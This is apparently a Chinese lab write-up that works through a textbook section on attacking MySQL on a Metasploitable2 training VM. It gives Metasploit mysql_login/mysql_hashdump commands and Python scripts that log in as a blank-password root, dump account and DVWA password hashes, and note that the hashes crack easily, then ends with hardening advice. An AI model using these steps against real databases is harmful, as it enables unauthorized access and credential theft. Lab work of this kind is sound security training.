---
title: 课本 7.4：用 Metasploit 打应用服务，我在 Metasploitable2 上重走了一遍
date: 2026-12-01
updated: 2026-12-05
category: 渗透测试
tags: [Metasploit, MySQL, 弱口令, Metasploitable2]
excerpt: 课本第 7 章 7.4 讲使用 Metasploit 对应用服务的测试路径。我在 Metasploitable2 的 MySQL 3306 上用协议等价的 Python 脚本完整走了一遍：读握手版本、验证空口令、查 mysql.user 并核对业务库暴露面。
---

实验目的：复现课本 P170 7.4「使用 Metasploit 对应用程序的攻击」所讲的攻击路径。

系统环境：Windows 物理机 + VMware；Metasploitable2 靶机 192.168.110.129，MySQL 5.0.51 默认监听 3306

实验工具：Metasploit（课本模块对照）、Python 3 + pymysql（同协议等价复现）

## 实施细节

1、先看课本 7.4 的核心逻辑。第 7 章讲渗透测试执行，7.4 聚焦数据库、Web 这类应用层服务。和找操作系统内核漏洞不同，应用服务测试往往从端口暴露、弱口令和高权限账号切入。

2、明确本次复现思路。本机实验环境没有装 Kali 和 Metasploit，这里按协议等价的方法复现：Metasploit 的 mysql_login 和 mysql_hashdump 底层都是建立 TCP 连接、解析 MySQL 握手包、尝试认证并查询系统表，直接用 Python 的 pymysql 走同一套协议交互，每一步请求和返回反而更透明。

3、先看靶机状态。本地 Metasploitable2（192.168.110.129）的 3306 端口对全网监听，且 root 账号为空口令，正好对应课本这一节的典型场景。

```text
3306/tcp  open  mysql  MySQL 5.0.51a-3ubuntu5
```

4、在 Windows 物理机 PowerShell 里读取 MySQL 握手包，确认服务端主动返回版本号。

```python
import socket
s = socket.socket(); s.settimeout(4)
s.connect(('192.168.110.129', 3306))
print(s.recv(64)[4:24])
```

![](../assets/img/lab/mysql-74-demo.png)

输出：

```text
b'\n5.0.51a-3ubuntu5\x00\x08\x00'
```

分析：MySQL 建立连接后的初始握手包会直接带出精确版本字符串，和 FTP banner 暴露版本是同一个原理。

5、课本用的两个模块，一个验账号，一个拖哈希。写在这里备查。

```bash
msfconsole
use auxiliary/scanner/mysql/mysql_login
set RHOSTS 192.168.110.129
set USERNAME root
set BLANK_PASSWORDS true
run
```

```bash
use auxiliary/scanner/mysql/mysql_hashdump
set RHOSTS 192.168.110.129
set USERNAME root
set PASSWORD ""
run
```

分析：mysql_login 只做一件事，拿字典一个个试，BLANK_PASSWORDS true 表示先试空口令，很多靶场和真实老系统都卡在这一步就进去了。mysql_hashdump 是拿到权限后读 mysql.user，把口令哈希导出来。

6、没有 msf 时的手工版，同一个路径用 Python 走一遍，反而能看清每一步在做什么。

```python
import pymysql

conn = pymysql.connect(host='192.168.110.129', user='root', password='',
                       ssl_disabled=True, charset='utf8')
cur = conn.cursor()
cur.execute('select version(), user(), @@version_compile_os')
print(cur.fetchone())
```

输出：

```text
('5.0.51a-3ubuntu5', 'root@192.168.110.1', 'debian-linux-gnu')
```

分析：第一行就是 root，口令是空的。到这里攻击其实已经结束，课本那节的「对应用程序的攻击」，门槛往往就这么低。注意 pymysql 连 5.0 版本要加 ssl_disabled=True，不然会在 TLS 握手阶段报 WRONG_VERSION_NUMBER。

7、接着读账号表。

```python
cur.execute('select user, host, password from mysql.user')
for row in cur.fetchall():
    print(row)
```

输出：

```text
('debian-sys-maint', '%', '')
('root', '%', '')
('guest', '%', '')
```

分析：三个账号全空口令，host 还是 %，意思是任何地址都能连。guest 这种匿名账号留着，等于给扫描器发邀请函。

8、再往下就是正常的拖库。

```python
cur.execute('show databases')
print([r[0] for r in cur.fetchall()])
```

输出：

```text
['information_schema', 'dvwa', 'metasploit', 'mysql', 'owasp10', 'tikiwiki', 'tikiwiki195']
```

```python
cur.execute('select user, password from dvwa.users')
for row in cur.fetchall():
    print(row)
```

输出：

```text
('admin',   '5f4dcc3b5aa765d61d8327deb882cf99')
('gordonb', 'e99a18c428cb38d5f260853678922e03')
('1337',    '8d3533d75ae2c3966d7e0d4fcc69216b')
('pablo',   '0d107d09f5bbe40cade3de5c71e9e9b7')
('smithy',  '5f4dcc3b5aa765d61d8327deb882cf99')
```

分析：5f4dcc3b5aa765d61d8327deb882cf99 是 password 的 MD5，e99a18c 开头那个是 abc123。这些哈希是 2008 年的老站遗物，反查一次就出明文，不加盐的哈希等于明文。

9、这条链真正的意思是三件事。应用层服务也是入口，打操作系统要挑漏洞，打应用服务很多时候只要一个空口令，成本低一个量级；一个账号的口令强度决定整个库的暴露面，拿到 root 之后 mysql.user 就是公开的，接着是业务库、业务数据，中间没有门槛；metasploit 只是把这两步包成了模块，理解之后没有 msf 也能做。

10、怎么修。root 空口令就用 SET PASSWORD FOR root@localhost = PASSWORD('强口令')；账号 host 是 % 的，改成只允许业务网段，其余 drop；匿名 guest 账号直接 DROP USER 'guest'@'%'；3306 不要对全网监听，bind-address 写 127.0.0.1，或者只放行应用服务器；业务账号只给具体库的 SELECT，别给 ALL。

11、补一句最小权限。mysql.user 只要能登录就能读，所以最小权限这条不只是防误操作，也是断掉哈希外泄这条路。

## 实验小结

7.4 我原本以为是讲某个高级漏洞利用，看完发现它讲的是常识：服务暴露、弱口令、权限过大。这三件事在靶场上很容易复现，在真实系统上也一样常见，只是没人愿意承认。

课本用 Metasploit 演示，是因为它把步骤包得整齐。换个工具走同样的路，理解反而更清楚。
